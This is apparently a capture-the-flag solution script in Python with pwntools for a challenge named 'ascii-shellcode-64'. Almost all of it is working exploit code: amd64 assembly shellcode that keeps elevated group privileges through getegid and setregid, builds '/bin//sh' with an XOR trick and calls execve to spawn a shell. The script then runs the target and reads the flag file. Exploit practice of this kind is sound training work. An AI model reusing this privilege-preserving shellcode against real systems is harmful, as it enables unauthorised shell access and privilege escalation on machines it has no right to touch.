from pwn import *
import re

context.arch = 'amd64'

shellcode = '''
    .att_syntax
    .att_mnemonic
 
    /* getegid() */
    push $108
    pop %rax
    syscall

    /* setregid(rgid, egid) */
    push %rax
    push %rax
    pop %rdi
    pop %rsi
    push $114
    pop %rax
    syscall

    push $0x31
    pop %rax
    xor $0x31, %al

    push %rax
    push %rax

    pop %rsi
    pop %rdx

    push $0x69622f2f
    push $0x68732f6e
    pop %rax
    xor %eax, 0x4(%rsp)

    /* execve */
    push %rsp
    pop %rdi
    push $59
    pop %rax
    syscall

'''

shellcode_bytes = asm(shellcode)

with open('shellcode.bin', 'wb') as f:
    f.write(shellcode_bytes)

io = process('./ascii-shellcode-64')

sleep(0.5)
io.sendline(b"cat flag")
flag = re.search(br'candl\{[ -z|~]*}', io.recvregex(br'candl\{[ -z|~]*}')).group(0)
print(flag)
